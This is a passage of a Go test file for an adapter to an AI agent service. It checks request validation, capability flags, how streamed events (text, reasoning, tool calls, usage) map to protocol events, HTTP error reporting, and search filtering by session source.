	if err != nil {
		t.Fatalf("Open refused a refresh-only password config: %v", err)
	}
	defer a.Close()
	if a.cfg.Session == nil {
		t.Fatal("Open did not build a session")
	}
}

// TestSendValidation: the adapter refuses an ambiguous request even when a
// library caller (not the CLI) sends it.
func TestSendValidation(t *testing.T) {
	a := &Adapter{}
	cases := []struct {
		name string
		req  agent.SendRequest
		want string
	}{
		{"both", agent.SendRequest{New: true, SessionID: "x", Text: "t"}, "mutually exclusive"},
		{"neither", agent.SendRequest{Text: "t"}, "one of --id or --new"},
		{"cwd-on-resume", agent.SendRequest{SessionID: "x", Cwd: "/tmp", Text: "t"}, "--cwd only applies"},
		{"no-text", agent.SendRequest{New: true}, "--text is required"},
	}
	for _, c := range cases {
		_, err := a.Send(context.Background(), c.req)
		if err == nil || !strings.Contains(err.Error(), c.want) {
			t.Errorf("%s: err = %v, want %q", c.name, err, c.want)
		}
	}
}

// TestCapabilitiesAdvertiseTheServiceSurface: Watch and Interrupt are the two
// capabilities the old transports could not honor, so they must be declared.
func TestCapabilitiesAdvertiseTheServiceSurface(t *testing.T) {
	a := &Adapter{}
	for _, want := range []agent.Cap{agent.CapList, agent.CapRead, agent.CapSearch,
		agent.CapWatch, agent.CapSend, agent.CapInterrupt, agent.CapNew, agent.CapResume} {
		if a.Capabilities()&want == 0 {
			t.Errorf("capabilities %s is missing %s", a.Capabilities(), want)
		}
	}
}

// TestEventMapping covers the table in docs/M7-H1.md §3, including the shapes
// that are easy to get wrong (a null delta is a segment boundary, not an empty
// message; tool args come as args_text or args).
func TestEventMapping(t *testing.T) {
	cases := []struct {
		name    string
		typ     string
		payload string
		want    proto.EventType
		wantOK  bool
		check   func(t *testing.T, ev proto.SendEvent)
	}{
		{"delta", "message.delta", `{"text":"API"}`, proto.EventAssistantText, true,
			func(t *testing.T, ev proto.SendEvent) {
				if ev.Text != "API" || ev.Frame != "message.delta" {
					t.Errorf("ev = %+v", ev)
				}
			}},
		{"delta-boundary", "message.delta", `{"text":null}`, "", false, nil},
		{"reasoning", "reasoning.delta", `{"text":"thinking"}`, proto.EventThinking, true, nil},
		{"tool-start", "tool.start", `{"name":"terminal","args_text":"ls -la"}`, proto.EventToolCall, true,
			func(t *testing.T, ev proto.SendEvent) {
				if ev.ToolName != "terminal" || ev.Text != "ls -la" {
					t.Errorf("ev = %+v", ev)
				}
			}},
		{"tool-complete", "tool.complete", `{"name":"terminal","result_text":"a b c","duration_s":1.5}`, proto.EventToolResult, true,
			func(t *testing.T, ev proto.SendEvent) {
				if ev.Text != "a b c" || ev.DurationMS != 1500 {
					t.Errorf("ev = %+v", ev)
				}
			}},
		{"usage", "session.usage", `{"usage":{"input":10,"output":4,"total":14,"cache_read":2}}`, proto.EventMeta, true,
			func(t *testing.T, ev proto.SendEvent) {
				if ev.Tokens == nil || ev.Tokens.Input != 10 || ev.Tokens.CacheRead != 2 {
					t.Errorf("tokens = %+v", ev.Tokens)
				}
			}},
		{"complete", "message.complete", `{"text":"API-OK","usage":{"total":14}}`, proto.EventTurnResult, true,
			func(t *testing.T, ev proto.SendEvent) {
				if ev.Text != "API-OK" || ev.Tokens == nil || ev.Tokens.Total != 14 {
					t.Errorf("ev = %+v", ev)
				}
			}},
		{"unmapped", "session.title", `{"title":"x"}`, "", false, nil},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			ev, ok := mapEvent(hermes.Event{Type: c.typ, SessionID: "rt-1", Seq: 7, Payload: []byte(c.payload)}, "stored-1")
			if ok != c.wantOK {
				t.Fatalf("ok = %v, want %v", ok, c.wantOK)
			}
			if !ok {
				return
			}
			if ev.Type != c.want {
				t.Errorf("type = %q, want %q", ev.Type, c.want)
			}
			if ev.SessionID != "stored-1" {
				t.Errorf("session = %q, want the stored id", ev.SessionID)
			}
			if ev.Seq != 7 {
				t.Errorf("seq = %d, want the gateway's seq", ev.Seq)
			}
			if c.check != nil {
				c.check(t, ev)
			}
		})
	}
}

// TestHTTPErrorIsReportedVerbatim: a 500 from the service must reach the caller
// with its status and body, not be rewritten into "something went wrong".
func TestHTTPErrorIsReportedVerbatim(t *testing.T) {
	srv := newFakeService(t)
	srv.sessions = nil
	srv.srv.Config.Handler = http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusInternalServerError)
		_, _ = w.Write([]byte(`{"detail":"Internal server error"}`))
	})
	_, err := srv.open(t).List(context.Background(), agent.ListOptions{})
	if err == nil {
		t.Fatal("List succeeded against a 500")
	}
	for _, want := range []string{"HTTP 500", "Internal server error"} {
		if !strings.Contains(err.Error(), want) {
			t.Errorf("err = %v, want it to mention %q", err, want)
		}
	}
}

// TestSearchSourceFilter: SearchOptions.Source keeps only hits whose session
// source matches, case-insensitively, and every hit reports its source so a
// caller can tell a filtered list from an unfiltered one. The filter runs in
// the adapter (the service has no reliable source parameter), so the returned
// slice is cut to Limit after filtering.
func TestSearchSourceFilter(t *testing.T) {
	rows := []map[string]any{
		{"session_id": "s1", "id": "s1", "snippet": "…roost…", "role": "user", "source": "feishu"},
		{"session_id": "s2", "id": "s2", "snippet": "…roost…", "role": "user", "source": "cli"},
		{"session_id": "s3", "id": "s3", "snippet": "…roost…", "role": "tool", "source": "cron"},
		{"session_id": "s4", "id": "s4", "snippet": "…roost…", "role": "tool", "source": "FEISHU"},
	}

	t.Run("no filter keeps every hit and reports the source", func(t *testing.T) {
		f := newFakeService(t)
		f.results = rows
		hits, err := f.open(t).Search(context.Background(), "roost", agent.SearchOptions{Limit: 10})
		if err != nil {
			t.Fatalf("Search: %v", err)
		}
		want := []string{"feishu", "cli", "cron", "FEISHU"}
		if len(hits) != len(want) {
			t.Fatalf("hits = %d, want %d", len(hits), len(want))
		}
		for i, w := range want {
			if hits[i].Source != w {
				t.Errorf("hits[%d].Source = %q, want %q", i, hits[i].Source, w)
			}
		}
	})

	t.Run("filter is case-insensitive", func(t *testing.T) {
		f := newFakeService(t)
		f.results = rows
		hits, err := f.open(t).Search(context.Background(), "roost",
			agent.SearchOptions{Limit: 10, Source: "feishu"})
		if err != nil {
			t.Fatalf("Search: %v", err)
		}
		if len(hits) != 2 {
			t.Fatalf("hits = %+v, want the two feishu/FEISHU rows", hits)
		}
		for _, h := range hits {
			if !strings.EqualFold(h.Source, "feishu") {
				t.Errorf("kept session %q from source %q", h.SessionID, h.Source)
			}
		}
	})

	t.Run("an unmatched filter is empty, not an error", func(t *testing.T) {
		f := newFakeService(t)
		f.results = rows
		hits, err := f.open(t).Search(context.Background(), "roost",
			agent.SearchOptions{Limit: 10, Source: "hermes-ui"})
		if err != nil {
			t.Fatalf("Search: %v", err)
		}
		if len(hits) != 0 {
			t.Fatalf("hits = %+v, want none", hits)
		}
	})

	t.Run("limit applies after filtering", func(t *testing.T) {
		f := newFakeService(t)
		f.results = rows
		hits, err := f.open(t).Search(context.Background(), "roost",
			agent.SearchOptions{Limit: 1, Source: "feishu"})
		if err != nil {
			t.Fatalf("Search: %v", err)
		}
		if len(hits) != 1 {
			t.Fatalf("hits = %d, want 1", len(hits))
		}
	})
}

// TestSearchSourceFilterWindow: a filtered query asks the service for a wider
// page (the filter drops rows in the adapter, so a narrow page would lose
// matches the caller never saw), while an unfiltered query asks for exactly
// Limit. The ceiling keeps a silly limit from becoming a silly request.
func TestSearchSourceFilterWindow(t *testing.T) {
	cases := []struct {
		name  string
		opt   agent.SearchOptions
		wantQ string
	}{
		{"unfiltered asks for limit", agent.SearchOptions{Limit: 5}, "5"},
		{"filtered asks for limit x window", agent.SearchOptions{Limit: 5, Source: "cli"}, "20"},
		{"filtered is capped", agent.SearchOptions{Limit: 2000, Source: "cli"}, "500"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			f := newFakeService(t)
			if _, err := f.open(t).Search(context.Background(), "roost", c.opt); err != nil {
				t.Fatalf("Search: %v", err)
			}
			f.mu.Lock()
			q := f.searchQuery
			f.mu.Unlock()
			if got := q.Get("limit"); got != c.wantQ {
				t.Errorf("service saw limit=%q, want %q", got, c.wantQ)
			}
			if got := q.Get("q"); got != "roost" {
				t.Errorf("service saw q=%q, want roost", got)
			}
		})
	}
}
